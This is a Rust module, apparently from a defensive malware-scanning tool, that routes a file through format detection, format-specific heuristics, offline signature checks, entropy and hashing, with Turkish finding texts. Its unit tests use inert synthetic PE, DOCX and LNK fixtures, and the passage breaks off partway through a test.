//! File analysis orchestrator.
//!
//! Pipeline for one file:
//!
//! 1. Magic-byte detection (`ss_magic`) and extension mismatch check.
//! 2. Route to the format analyser: PE (`ss_pe`), scripts (`ss_scripts`),
//!    OOXML/OLE/PDF/LNK/URL/RTF/MSIX (`ss_documents`), archives
//!    (`ss_archive`) or identity-only for other formats.
//! 3. Authenticode signature check (`ss_signature`) for PE/MSI files, offline
//!    only (no network/revocation lookups).
//! 4. Whole-file entropy check, hashes (`ss_hash`: SHA-256, SHA-512, BLAKE3),
//!    extension-mismatch and high-entropy findings.
//!
//! This crate is pure and has no database, IPC or file-system monitoring
//! dependencies. It never executes, extracts or modifies the input file.

use std::fs;
use std::io::Read;
use std::path::Path;
use std::time::{Duration, Instant};

use serde::{Deserialize, Serialize};
use serde_json::{Map, Value, json};
use ss_archive::{ArchiveAnalysis, ArchiveFormat, ArchiveLimits};
use ss_core::analysis::{Finding, max_severity as max_finding_severity, normalize_findings};
use ss_core::model::Severity;
use ss_hash::FileHashes;
use ss_magic::{
    FormatKind, MAGIC_PROBE_BYTES, extension_matches, extension_of, is_executable_extension,
    is_script_extension, shannon_entropy,
};
use ss_signature::{SignatureInfo, SignatureStatus};

/// Support levels stored in `file_analysis.support_level`.
pub mod support {
    /// Format unknown / not analysed.
    pub const UNKNOWN: u8 = 0;
    /// Identity only (magic type, hashes, extension checks).
    pub const IDENTITY: u8 = 1;
    /// Static heuristic analysis (explainable findings).
    pub const HEURISTICS: u8 = 2;
}

/// Analysis resource limits (mapped from `[analysis]` config).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct AnalysisLimits {
    /// Maximum file size that is read and deeply analysed. Larger files are
    /// reported as `too_large` without hashing or deep inspection.
    pub max_file_bytes: u64,
    /// Declared total expanded bytes before archive size limits trigger.
    pub max_archive_expanded_bytes: u64,
    /// Maximum archive entries inspected across all nesting levels.
    pub max_archive_entries: usize,
    /// Maximum nested archive depth.
    pub max_archive_depth: usize,
    /// Soft wall-clock budget for one analysis (checked between stages).
    pub max_analysis_secs: u64,
    /// In-memory cap for one nested archive / gzip payload.
    pub max_archive_nested_bytes: usize,
    /// Compression ratio heuristic threshold.
    pub max_compression_ratio: u64,
}

impl Default for AnalysisLimits {
    fn default() -> Self {
        Self {
            // 128 MiB keeps peak memory bounded with (default) 2 concurrent
            // analyses; the value is configurable (`analysis.max_file_bytes`).
            max_file_bytes: 128 * 1024 * 1024,
            max_archive_expanded_bytes: 512 * 1024 * 1024,
            max_archive_entries: 10_000,
            max_archive_depth: 3,
            max_analysis_secs: 10,
            max_archive_nested_bytes: 64 * 1024 * 1024,
            max_compression_ratio: 100,
        }
    }
}

impl AnalysisLimits {
    /// Builds limits from the `[analysis]` config section.
    pub fn from_config(config: &ss_core::config::AnalysisConfig) -> Self {
        Self {
            max_file_bytes: config.max_file_bytes,
            max_archive_expanded_bytes: config.max_archive_expanded_bytes,
            max_archive_entries: config.max_archive_entries,
            max_archive_depth: config.max_archive_depth,
            max_analysis_secs: config.max_analysis_secs,
            max_archive_nested_bytes: 64 * 1024 * 1024,
            max_compression_ratio: 100,
        }
    }

    fn archive_limits(&self) -> ArchiveLimits {
        ArchiveLimits {
            max_entries: self.max_archive_entries,
            max_expanded_bytes: self.max_archive_expanded_bytes,
            max_depth: self.max_archive_depth,
            max_nested_bytes: self.max_archive_nested_bytes,
            max_compression_ratio: self.max_compression_ratio,
        }
    }
}

/// Error returned by [`analyze_path`].
#[derive(Debug, thiserror::Error)]
pub enum AnalyzeError {
    #[error("dosya okunamadı: {0}")]
    Io(#[from] std::io::Error),
    #[error("yol bir normal dosya değil")]
    NotAFile,
}

/// Result of analysing one file. Serialisable report; persisted by the service.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct FileAnalysisReport {
    pub file_name: String,
    pub size_bytes: u64,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub extension: Option<String>,
    /// Real format id from magic bytes (e.g. `pe`, `zip`, `pdf`).
    pub real_type: String,
    pub mime_type: String,
    /// 0 = unknown, 1 = identity only, 2 = static heuristics.
    pub support_level: u8,
    /// `analyzed` or `too_large`.
    pub status: String,
    /// SHA-256, SHA-512 and BLAKE3 hashes (absent when skipped).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub hashes: Option<FileHashes>,
    /// Whole-file Shannon entropy in bits per byte (absent when skipped).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub entropy: Option<f64>,
    /// Authenticode result for PE/MSI files (offline verification only).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub signature: Option<SignatureInfo>,
    /// Explainable findings, sorted by severity (highest first).
    pub findings: Vec<Finding>,
    /// Route + format-specific summary, stored in `file_analysis.details_json`.
    pub details: Value,
    pub duration_ms: u64,
}

impl FileAnalysisReport {
    /// Highest finding severity (`Info` when there are no findings).
    pub fn max_severity(&self) -> Severity {
        max_finding_severity(&self.findings)
    }
}

/// Analyses a file on disk. Returns `Err` only when the file cannot be read at
/// all; oversized files produce a `too_large` report instead.
pub fn analyze_path(
    path: &Path,
    limits: &AnalysisLimits,
) -> Result<FileAnalysisReport, AnalyzeError> {
    let started = Instant::now();
    let meta = fs::metadata(path)?;
    if !meta.is_file() {
        return Err(AnalyzeError::NotAFile);
    }
    let file_name = path
        .file_name()
        .map(|n| n.to_string_lossy().to_string())
        .filter(|n| !n.is_empty())
        .unwrap_or_else(|| "dosya".to_string());
    let size = meta.len();

    if size > limits.max_file_bytes {
        // Only a bounded prefix is read to guess the real type.
        let mut prefix = Vec::new();
        if let Ok(mut file) = fs::File::open(path) {
            let _ = file
                .by_ref()
                .take(MAGIC_PROBE_BYTES as u64)
                .read_to_end(&mut prefix);
        }
        let detection = ss_magic::detect(&prefix);
        let extension = extension_of(&file_name);
        let mut findings = Vec::new();
        if let Some(ext) = &extension {
            push_extension_mismatch(&mut findings, &file_name, ext, detection.kind);
        }
        findings.push(
            Finding::new(
                "file.too_large",
                "file",
                Severity::Medium,
                "Dosya analiz boyutu sınırını aşıyor",
                "Dosya yapılandırılmış analiz boyutu sınırından büyük olduğu için içerik analizi, hash hesaplama ve imza kontrolü atlandı. Dosya türü yalnızca ilk baytlardan ve uzantıdan tahmin edildi.",
            )
            .with_evidence(format!(
                "{} bayt (sınır {} bayt)",
                size, limits.max_file_bytes
            )),
        );
        normalize_findings(&mut findings);
        return Ok(FileAnalysisReport {
            file_name,
            size_bytes: size,
            extension,
            real_type: detection.kind.id().to_string(),
            mime_type: detection.kind.mime_type().to_string(),
            support_level: support::IDENTITY,
            status: "too_large".to_string(),
            hashes: None,
            entropy: None,
            signature: None,
            findings,
            details: json!({ "route": "too_large", "detectedByPrefix": detection.kind.id() }),
            duration_ms: started.elapsed().as_millis() as u64,
        });
    }

    let bytes = fs::read(path)?;
    Ok(analyze_inner(
        &file_name,
        &bytes,
        Some(path),
        limits,
        started,
    ))
}

/// Analyses an in-memory buffer. `name` is used for the extension and display
/// name; it may be a path.
pub fn analyze_bytes(name: &str, bytes: &[u8], limits: &AnalysisLimits) -> FileAnalysisReport {
    let started = Instant::now();
    let file_name = name
        .rsplit(['\\', '/'])
        .next()
        .filter(|n| !n.is_empty())
        .unwrap_or(name)
        .to_string();
    analyze_inner(&file_name, bytes, None, limits, started)
}

fn put_detail<T: Serialize>(details: &mut Map<String, Value>, key: &str, value: &T) {
    if let Ok(v) = serde_json::to_value(value) {
        details.insert(key.to_string(), v);
    }
}

fn analyze_inner(
    file_name: &str,
    bytes: &[u8],
    path: Option<&Path>,
    limits: &AnalysisLimits,
    started: Instant,
) -> FileAnalysisReport {
    let deadline = started + Duration::from_secs(limits.max_analysis_secs);
    let extension = extension_of(file_name);
    let detection = ss_magic::detect(bytes);
    let kind = detection.kind;
    let hashes = ss_hash::hash_bytes(bytes);
    let entropy = shannon_entropy(bytes);

    let mut findings: Vec<Finding> = Vec::new();
    let mut details = Map::new();
    let route: &'static str;
    let mut support_level = support::IDENTITY;
    let mut signature: Option<SignatureInfo> = None;
    let mut budget_noted = false;

    // --- Extension mismatch ---------------------------------------------------
    if let Some(ext) = &extension {
        push_extension_mismatch(&mut findings, file_name, ext, kind);
    }

    let budget_expired = || Instant::now() >= deadline;
    let note_budget = |noted: &mut bool, findings: &mut Vec<Finding>| {
        if !*noted {
            *noted = true;
            findings.push(Finding::new(
                "file.time_budget",
                "file",
                Severity::Low,
                "Analiz süre sınırına ulaşıldı",
                "Bu dosyanın analizi yapılandırılmış süre sınırı içinde tamamlanamadı; bazı ileri düzey kontroller atlandı. Sonuçlar eksik olabilir.",
            ));
        }
    };

    let mut signature_target = kind == FormatKind::Pe;

    // --- Routing --------------------------------------------------------------
    if budget_expired() {
        note_budget(&mut budget_noted, &mut findings);
        route = "budget_exhausted";
    } else {
        match kind {
            FormatKind::Pe => {
                route = "pe";
                support_level = support::HEURISTICS;
                match ss_pe::analyze(bytes) {
                    Ok(pe) => {
                        findings.extend(pe.findings);
                        put_detail(&mut details, "pe", &pe.summary);
                    }
                    Err(err) => {
                        support_level = support::IDENTITY;
                        findings.push(parse_error_finding("pe", "PE", &err.to_string()));
                    }
                }
            }
            FormatKind::Zip => match ss_documents::zip_entry_names(bytes) {
                Ok(names) => {
                    if ss_documents::detect_ooxml_kind(&names).is_some() {
                        route = "ooxml";
                        support_level = support::HEURISTICS;
                        match ss_documents::analyze_ooxml(bytes) {
                            Ok(ooxml) => {
                                findings.extend(ooxml.findings);
                                put_detail(&mut details, "ooxml", &ooxml.summary);
                            }
                            Err(err) => {
                                support_level = support::IDENTITY;
                                findings.push(parse_error_finding(
                                    "document",
                                    "OOXML belgesi",
                                    &err.to_string(),
                                ));
                            }
                        }
                    } else if ss_documents::detect_msix(&names) {
                        route = "msix";
                        support_level = support::HEURISTICS;
                        match ss_documents::analyze_msix(bytes) {
                            Ok(msix) => {
                                findings.extend(msix.findings);
                                put_detail(&mut details, "msix", &msix.summary);
                            }
                            Err(err) => {
                                support_level = support::IDENTITY;
                                findings.push(parse_error_finding(
                                    "document",
                                    "MSIX paketi",
                                    &err.to_string(),
                                ));
                            }
                        }
                    } else {
                        route = "archive";
                        support_level = support::HEURISTICS;
                        match ss_archive::analyze_zip(bytes, &limits.archive_limits()) {
                            Ok(archive) => {
                                findings.extend(archive.findings);
                                put_detail(&mut details, "archive", &archive.summary);
                            }
                            Err(err) => {
                                support_level = support::IDENTITY;
                                findings.push(parse_error_finding(
                                    "archive",
                                    "ZIP arşivi",
                                    &err.to_string(),
                                ));
                            }
                        }
                    }
                }
                Err(err) => {
                    route = "archive";
                    support_level = support::IDENTITY;
                    findings.push(parse_error_finding(
                        "archive",
                        "ZIP arşivi",
                        &err.to_string(),
                    ));
                }
            },
            FormatKind::Ole => {
                support_level = support::HEURISTICS;
                match ss_documents::analyze_ole(bytes) {
                    Ok(ole) => {
                        findings.extend(ole.findings);
                        put_detail(&mut details, "ole", &ole.summary);
                        if ole.summary.document_type == "msi" {
                            route = "msi";
                            // MSI: only identity + stream inventory is available.
                            support_level = support::IDENTITY;
                            signature_target = true;
                        } else {
                            route = "ole";
                        }
                    }
                    Err(err) => {
                        route = "ole";
                        support_level = support::IDENTITY;
                        findings.push(parse_error_finding(
                            "document",
                            "OLE belgesi",
                            &err.to_string(),
                        ));
                    }
                }
            }
            FormatKind::Pdf => {
                route = "pdf";
                support_level = support::HEURISTICS;
                let pdf = ss_documents::analyze_pdf(bytes);
                findings.extend(pdf.findings);
                put_detail(&mut details, "pdf", &pdf.summary);
            }
            FormatKind::Rtf => {
                route = "rtf";
                support_level = support::HEURISTICS;
                let rtf = ss_documents::analyze_rtf(bytes);
                findings.extend(rtf.findings);
                put_detail(&mut details, "rtf", &rtf.summary);
            }
            FormatKind::Lnk => {
                route = "lnk";
                support_level = support::HEURISTICS;
                match ss_documents::analyze_lnk(bytes) {
                    Ok(lnk) => {
                        findings.extend(lnk.findings);
                        put_detail(&mut details, "lnk", &lnk.summary);
                    }
                    Err(err) => {
                        support_level = support::IDENTITY;
                        findings.push(parse_error_finding(
                            "document",
                            "LNK kısayolu",
                            &err.to_string(),
                        ));
                    }
                }
            }
            FormatKind::UrlShortcut => {
                route = "url_shortcut";
                support_level = support::HEURISTICS;
                let url = ss_documents::analyze_url_shortcut(bytes);
                findings.extend(url.findings);
                put_detail(&mut details, "url", &url.summary);
            }
            FormatKind::Tar => {
                route = "archive";
                support_level = support::HEURISTICS;
                match ss_archive::analyze_tar(bytes, &limits.archive_limits()) {
                    Ok(archive) => {
                        findings.extend(archive.findings);
                        put_detail(&mut details, "archive", &archive.summary);
                    }
                    Err(err) => {
                        support_level = support::IDENTITY;
                        findings.push(parse_error_finding(
                            "archive",
                            "TAR arşivi",
                            &err.to_string(),
                        ));
                    }
                }
            }
            FormatKind::Gzip => {
                route = "archive";
                support_level = support::HEURISTICS;
                match ss_archive::analyze_gzip(bytes, &limits.archive_limits()) {
                    Ok(archive) => {
                        findings.extend(archive.findings);
                        put_detail(&mut details, "archive", &archive.summary);
                    }
                    Err(err) => {
                        support_level = support::IDENTITY;
                        findings.push(parse_error_finding(
                            "archive",
                            "GZIP arşivi",
                            &err.to_string(),
                        ));
                    }
                }
            }
            FormatKind::SevenZip
            | FormatKind::Rar
            | FormatKind::Cab
            | FormatKind::Iso
            | FormatKind::Bzip2
            | FormatKind::Xz => {
                route = "archive_unsupported";
                support_level = support::IDENTITY;
                let format = match kind {
                    FormatKind::SevenZip => Some(ArchiveFormat::SevenZip),
                    FormatKind::Rar => Some(ArchiveFormat::Rar),
                    FormatKind::Cab => Some(ArchiveFormat::Cab),
                    FormatKind::Iso => Some(ArchiveFormat::Iso),
                    _ => None,
                };
                let analysis: ArchiveAnalysis = match format {
                    Some(f) => ss_archive::analyze_unsupported(f),
                    None => {
                        let label = kind.id();
                        let mut archived = ss_archive::analyze_unsupported(ArchiveFormat::SevenZip);
                        archived.summary.format = label.to_string();
                        archived.findings.iter_mut().for_each(|f| {
                            f.evidence =
                                Some(format!("{label} arşivi (içerik listesi çıkarılamıyor)"));
                        });
                        archived
                    }
                };
                findings.extend(analysis.findings);
                put_detail(&mut details, "archive", &analysis.summary);
            }
            FormatKind::Text | FormatKind::Xml | FormatKind::Html => {
                let ext = extension.as_deref().unwrap_or("");
                if is_script_extension(ext) || ext == "reg" {
                    route = "script";
                    support_level = support::HEURISTICS;
                    let script = ss_scripts::analyze(bytes, Some(ext));
                    findings.extend(script.findings);
                    put_detail(&mut details, "script", &script.summary);
                } else {
                    route = "text";
                    support_level = support::IDENTITY;
                    let (decoded, encoding) = ss_scripts::decode_script_text(bytes);
                    let sample_len = decoded.len().min(ss_scripts::MAX_SCAN_BYTES);
                    let truncated = decoded.len() > ss_scripts::MAX_SCAN_BYTES;
                    let end = {
                        let mut end = sample_len;
                        while end > 0 && !decoded.is_char_boundary(end) {
                            end -= 1;
                        }
                        end
                    };
                    let sample = &decoded[..end];
                    put_detail(
                        &mut details,
                        "text",
                        &json!({
                            "encoding": encoding,
                            "lineCount": sample.lines().count(),
                            "truncated": truncated,
                        }),
                    );
                }
            }
            FormatKind::Empty => {
                route = "empty";
                support_level = support::UNKNOWN;
            }
            FormatKind::UnknownBinary => {
                route = "identity";
                support_level = support::UNKNOWN;
            }
            // Identity-only formats: known images, audio, video, sqlite, ELF, Mach-O.
            _ => {
                route = "identity";
                support_level = support::IDENTITY;
            }
        }
    }

    // --- Authenticode (PE / MSI only, offline) --------------------------------
    if signature_target && let Some(file_path) = path {
        if budget_expired() {
            note_budget(&mut budget_noted, &mut findings);
        } else {
            let info = ss_signature::verify_file(file_path);
            push_signature_findings(&mut findings, &info);
            signature = Some(info);
        }
    }

    // --- Whole-file high entropy ----------------------------------------------
    const HIGH_ENTROPY_THRESHOLD: f64 = 7.5;
    const HIGH_ENTROPY_MIN_BYTES: usize = 64 * 1024;
    let entropy_expected = matches!(
        kind,
        FormatKind::Zip
            | FormatKind::Gzip
            | FormatKind::SevenZip
            | FormatKind::Rar
            | FormatKind::Bzip2
            | FormatKind::Xz
            | FormatKind::Tar
            | FormatKind::Cab
            | FormatKind::Iso
            | FormatKind::Png
            | FormatKind::Jpeg
            | FormatKind::Gif
            | FormatKind::Bmp
            | FormatKind::Webp
            | FormatKind::Ico
            | FormatKind::Mp3
            | FormatKind::Mp4
            | FormatKind::Avi
            | FormatKind::Mkv
            | FormatKind::Wav
            | FormatKind::Ogg
            | FormatKind::Flac
            | FormatKind::Sqlite
    );
    if !entropy_expected
        && bytes.len() >= HIGH_ENTROPY_MIN_BYTES
        && entropy >= HIGH_ENTROPY_THRESHOLD
    {
        findings.push(
            Finding::new(
                "file.high_entropy",
                "file",
                Severity::Low,
                "Dosya içeriği yüksek entropili (şifreli veya paketlenmiş olabilir)",
                "Dosyanın tamamı neredeyse rastgele veri gibi görünüyor (entropi 7.5/8 üzeri). Bu durum şifrelenmiş içerik, sıkıştırılmış veri veya paketlenmiş/şifreli zararlı yazılım anlamına gelebilir; tek başına zararlı olduğunu kanıtlamaz.",
            )
            .with_evidence(format!(
                "entropi {entropy:.2} / 8.0, {} bayt",
                bytes.len()
            )),
        );
    }

    normalize_findings(&mut findings);
    let mut details_value = Value::Object(details);
    if let Value::Object(map) = &mut details_value {
        map.insert("route".to_string(), Value::String(route.to_string()));
        map.insert(
            "detectedBy".to_string(),
            Value::String(detection.kind.id().to_string()),
        );
        if let Some(offset) = detection.signature_offset
            && offset > 0
        {
            map.insert("signatureOffset".to_string(), json!(offset));
        }
    }

    FileAnalysisReport {
        file_name: file_name.to_string(),
        size_bytes: bytes.len() as u64,
        extension,
        real_type: kind.id().to_string(),
        mime_type: kind.mime_type().to_string(),
        support_level,
        status: "analyzed".to_string(),
        hashes: Some(hashes),
        entropy: Some(entropy),
        signature,
        findings,
        details: details_value,
        duration_ms: started.elapsed().as_millis() as u64,
    }
}

fn parse_error_finding(analyzer: &str, format_label: &str, detail: &str) -> Finding {
    Finding::new(
        "file.parse_error",
        analyzer,
        Severity::Low,
        "Dosya yapısı ayrıştırılamadı",
        format!(
            "Dosya {format_label} olarak tanındı ancak yapısı okunamadı (bozuk, kesilmiş veya alışılmadık biçimde olabilir). İçerik analizi sınırlı kaldı."
        ),
    )
    .with_evidence(detail)
}

fn push_extension_mismatch(
    findings: &mut Vec<Finding>,
    file_name: &str,
    ext: &str,
    kind: FormatKind,
) {
    // An empty file says nothing about its real type; no mismatch is reported.
    if kind == FormatKind::Empty || extension_matches(ext, kind) != Some(false) {
        return;
    }
    let display = file_name.chars().take(80).collect::<String>();
    if kind == FormatKind::Pe && !is_executable_extension(ext) {
        findings.push(
            Finding::new(
                "file.extension_mismatch",
                "file",
                Severity::High,
                "Çalıştırılabilir içerik zararsız görünen uzantıyla gizlenmiş",
                "Dosyanın içeriği Windows çalıştırılabilir programı (PE) olduğu halde uzantısı farklı bir tür gösteriyor. Bu yöntem bir programı belge, resim veya metin dosyası gibi göstermek için kullanılır; dosyayı açmadan önce dikkatli olunmalıdır.",
            )
            .with_evidence(format!(
                "{display}: uzantı .{ext}, gerçek tür PE (MZ/PE başlığı)"
            )),
        );
    } else if is_executable_extension(ext) && kind != FormatKind::Pe {
        findings.push(
            Finding::new(
                "file.extension_mismatch",
                "file",
                Severity::Medium,
                "Çalıştırılabilir uzantılı dosya gerçekte PE değil",
                "Dosya çalıştırılabilir bir uzantı taşıyor ancak içeriği Windows PE biçiminde değil. Dosya bozuk, farklı bir biçimde veya bilinçli olarak yanıltıcı olabilir.",
            )
            .with_evidence(format!("{display}: uzantı .{ext}, algılanan tür {}", kind.id())),
        );
    } else {
        let critical = matches!(
            kind,
            FormatKind::Ole
                | FormatKind::Pdf
                | FormatKind::Zip
                | FormatKind::Lnk
                | FormatKind::UrlShortcut
        );
        findings.push(
            Finding::new(
                "file.extension_mismatch",
                "file",
                if critical { Severity::Medium } else { Severity::Low },
                "Uzantı ile gerçek içerik türü uyuşmuyor",
                "Dosyanın uzantısı ile içeriğinden algılanan gerçek tür farklı. Uzantılar kolayca değiştirilebilir; dosya türü içerikten doğrulanmalıdır.",
            )
            .with_evidence(format!("{display}: uzantı .{ext}, algılanan tür {}", kind.id())),
        );
    }
}

fn push_signature_findings(findings: &mut Vec<Finding>, info: &SignatureInfo) {
    let evidence = info
        .signer
        .clone()
        .or_else(|| info.trust_status.clone())
        .unwrap_or_default();
    match info.status {
        SignatureStatus::Valid => {}
        SignatureStatus::NotSigned => {
            let mut f = Finding::new(
                "signature.not_signed",
                "signature",
                Severity::Low,
                "Dijital imza yok",
                "Çalıştırılabilir veya kurulum paketi gömülü bir Authenticode dijital imzası taşımıyor. İmzasız olması tek başına zararlı olduğunu göstermez; ancak dosyanın yayıncısı kriptografik olarak doğrulanamaz. Kaynağı bilinmeyen dosyalar çalıştırılmamalıdır.",
            );
            if !evidence.is_empty() {
                f = f.with_evidence(&evidence);
            }
            findings.push(f);
        }
        SignatureStatus::Invalid => {
            findings.push(
                Finding::new(
                    "signature.invalid",
                    "signature",
                    Severity::High,
                    "Dijital imza geçersiz",
                    "Dosyada Authenticode imzası bulunuyor ancak imza bütünlük doğrulamasından geçemedi. Dosya imzalandıktan sonra değiştirilmiş (kurcalanmış) veya imza bozuk olabilir.",
                )
                .with_evidence(&evidence),
            );
        }
        SignatureStatus::Untrusted => {
            findings.push(
                Finding::new(
                    "signature.untrusted",
                    "signature",
                    Severity::Medium,
                    "Dijital imza güvenilir bir kök sertifikaya dayanmıyor",
                    "Dosyanın imzası mevcut ancak sertifika zinciri bu bilgisayarda güvenilen kök sertifikalara dayanmıyor, süresi dolmuş veya iptal edilmiş olabilir. Doğrulama çevrimdışı (yerel sertifika deposu/önbellek) yapıldı; iptal durumu kontrol edilmedi.",
                )
                .with_evidence(&evidence),
            );
        }
        SignatureStatus::Unverified => {
            findings.push(
                Finding::new(
                    "signature.unverified",
                    "signature",
                    Severity::Info,
                    "Dijital imza doğrulanamadı",
                    "Dosyanın imzası bu ortamda doğrulanamadı (desteklenmeyen biçim veya doğrulama hatası). Doğrulama çevrimdışı yapıldı; ağ üzerinden iptal veya zincir kontrolü denenmedi.",
                )
                .with_evidence(&evidence),
            );
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use base64::Engine as _;
    use std::io::Write;
    use zip::CompressionMethod;
    use zip::write::SimpleFileOptions;

    fn ids(report: &FileAnalysisReport) -> Vec<&str> {
        report.findings.iter().map(|f| f.rule_id.as_str()).collect()
    }

    fn build_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
        let mut cursor = std::io::Cursor::new(Vec::new());
        {
            let mut writer = zip::ZipWriter::new(&mut cursor);
            let opts = SimpleFileOptions::default().compression_method(CompressionMethod::Deflated);
            for (name, data) in entries {
                writer.start_file(*name, opts).unwrap();
                writer.write_all(data).unwrap();
            }
            writer.finish().unwrap();
        }
        cursor.into_inner()
    }

    /// Minimal but structurally valid PE32+ executable with a single `.text`
    /// section (0x400 bytes, no imports/exports/certificate).
    fn minimal_pe() -> Vec<u8> {
        let mut b = vec![0u8; 0x400];
        b[..2].copy_from_slice(b"MZ");
        b[0x3C..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        b[0x80..0x84].copy_from_slice(b"PE\0\0");
        // COFF header
        b[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        b[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        b[0x94..0x96].copy_from_slice(&0xF0u16.to_le_bytes());
        b[0x96..0x98].copy_from_slice(&0x0022u16.to_le_bytes());
        // Optional header (PE32+)
        let opt = 0x98;
        b[opt..opt + 2].copy_from_slice(&0x20Bu16.to_le_bytes());
        b[opt + 4..opt + 8].copy_from_slice(&0x200u32.to_le_bytes());
        b[opt + 16..opt + 20].copy_from_slice(&0x1000u32.to_le_bytes());
        b[opt + 20..opt + 24].copy_from_slice(&0x1000u32.to_le_bytes());
        b[opt + 24..opt + 32].copy_from_slice(&0x1_4000_0000u64.to_le_bytes());
        b[opt + 32..opt + 36].copy_from_slice(&0x1000u32.to_le_bytes());
        b[opt + 36..opt + 40].copy_from_slice(&0x200u32.to_le_bytes());
        b[opt + 40..opt + 42].copy_from_slice(&6u16.to_le_bytes());
        b[opt + 48..opt + 50].copy_from_slice(&6u16.to_le_bytes());
        b[opt + 56..opt + 60].copy_from_slice(&0x2000u32.to_le_bytes());
        b[opt + 60..opt + 64].copy_from_slice(&0x200u32.to_le_bytes());
        b[opt + 68..opt + 70].copy_from_slice(&3u16.to_le_bytes());
        b[opt + 72..opt + 80].copy_from_slice(&0x10_0000u64.to_le_bytes());
        b[opt + 80..opt + 88].copy_from_slice(&0x1000u64.to_le_bytes());
        b[opt + 88..opt + 96].copy_from_slice(&0x10_0000u64.to_le_bytes());
        b[opt + 96..opt + 104].copy_from_slice(&0x1000u64.to_le_bytes());
        b[opt + 108..opt + 112].copy_from_slice(&16u32.to_le_bytes());
        // Section header `.text`
        let sec = opt + 0xF0; // 0x188
        b[sec..sec + 8].copy_from_slice(b".text\0\0\0");
        b[sec + 8..sec + 12].copy_from_slice(&0x100u32.to_le_bytes());
        b[sec + 12..sec + 16].copy_from_slice(&0x1000u32.to_le_bytes());
        b[sec + 16..sec + 20].copy_from_slice(&0x200u32.to_le_bytes());
        b[sec + 20..sec + 24].copy_from_slice(&0x200u32.to_le_bytes());
        b[sec + 36..sec + 40].copy_from_slice(&0x6000_0020u32.to_le_bytes());
        // Section data: ret + int3 padding
        b[0x200] = 0xC3;
        for byte in b.iter_mut().skip(0x201) {
            *byte = 0xCC;
        }
        b
    }

    fn build_lnk_unicode(arguments: &str) -> Vec<u8> {
        let mut out = vec![0u8; 0x4C];
        out[0..4].copy_from_slice(&0x4Cu32.to_le_bytes());
        out[4..20].copy_from_slice(&[
            0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00,
            0x00, 0x46,
        ]);
        let flags: u32 = 0x80 | 0x20; // IS_UNICODE | ARGUMENTS
        out[0x14..0x18].copy_from_slice(&flags.to_le_bytes());
        out[0x3C..0x40].copy_from_slice(&1u32.to_le_bytes());
        let utf16: Vec<u16> = arguments.encode_utf16().collect();
        out.extend_from_slice(&(utf16.len() as u16).to_le_bytes());
        for unit in utf16 {
            out.extend_from_slice(&unit.to_le_bytes());
        }
        out
    }

    fn docx_with_macro() -> Vec<u8> {
        build_zip(&[
            ("[Content_Types].xml", b"<Types/>"),
            ("word/document.xml", b"<w:document><w:body/></w:document>"),
            ("word/vbaProject.bin", b"macro-bytes"),
        ])
    }

    #[test]
    fn synthetic_pe_is_routed_to_pe_analyzer() {
        let limits = AnalysisLimits::default();
        let report = analyze_bytes("tool.exe", &minimal_pe(), &limits);
        assert_eq!(report.real_type, "pe");
        assert_eq!(
            report.mime_type,
            "application/vnd.microsoft.portable-executable"
        );
        assert_eq!(report.support_level, support::HEURISTICS);
        assert_eq!(report.status, "analyzed");
        assert_eq!(report.extension.as_deref(), Some("exe"));
        assert_eq!(report.details["route"], "pe");
        assert_eq!(report.details["detectedBy"], "pe");
        assert_eq!(report.details["pe"]["is64Bit"], true);
        assert_eq!(
            report.details["pe"]["sections"].as_array().unwrap().len(),
            1
        );
        let hashes = report.hashes.as_ref().unwrap();
        assert_eq!(hashes.hash_status, "complete");
        assert_eq!(hashes.size_bytes, 0x400);
        assert_eq!(hashes.sha256.len(), 64);
        assert!(
            !ids(&report).contains(&"file.extension_mismatch"),
            "{:?}",
            report.findings
        );
        assert!(report.entropy.is_some());
        // analyze_bytes has no path, so no signature can be verified.
        assert!(report.signature.is_none());
    }

    #[test]
    fn pe_disguised_as_pdf_is_high_severity_extension_mismatch() {
        let limits = AnalysisLimits::default();
        let report = analyze_bytes("invoice.pdf", &minimal_pe(), &limits);
        assert_eq!(report.real_type, "pe");
        let mismatch = report
            .findings
            .iter()
            .find(|f| f.rule_id == "file.extension_mismatch")
            .expect("mismatch finding");
        assert_eq!(mismatch.severity, Severity::High);
        assert!(mismatch.explanation.contains("çalıştırılabilir"));
        assert_eq!(report.max_severity(), Severity::High);
    }

    #[test]
    fn executable_extension_with_non_pe_content_is_medium_mismatch() {
        let limits = AnalysisLimits::default();
        let report = analyze_bytes("notreally.exe", b"hello, I am plain text\n", &limits);
        assert_eq!(report.real_type, "text");
        let mismatch = report
            .findings
            .iter()
            .find(|f| f.rule_id == "file.extension_mismatch")
            .expect("mismatch finding");
        assert_eq!(mismatch.severity, Severity::Medium);
    }

    #[test]
    fn analyze_path_hashes_file_and_checks_signature_for_pe() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("tool.exe");
        let pe = minimal_pe();
        fs::write(&path, &pe).unwrap();
        let limits = AnalysisLimits::default();
        let report = analyze_path(&path, &limits).unwrap();
        assert_eq!(report.status, "analyzed");
        let expected = ss_hash::hash_bytes(&pe);
        assert_eq!(report.hashes.as_ref().unwrap(), &expected);
        let disk = ss_hash::hash_file(&path, Some(1024 * 1024), false).unwrap();
        assert_eq!(&disk, &expected);
        let sig = report.signature.as_ref().expect("signature result for PE");
        // A synthetic unsigned PE must never verify as a trusted signature.
        assert_ne!(sig.status, SignatureStatus::Valid);
        assert!(sig.offline_chain);
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.rule_id.starts_with("signature.")),
            "{:?}",
            report.findings
        );
    }

    #[test]
    fn analyze_path_rejects_missing_file_and_directory() {
        let dir = tempfile::tempdir().unwrap();
        let limits = AnalysisLimits::default();
        let err = analyze_path(&dir.path().join("missing.bin"), &limits).unwrap_err();
        assert!(matches!(err, AnalyzeError::Io(_)));
        let err = analyze_path(dir.path(), &limits).unwrap_err();
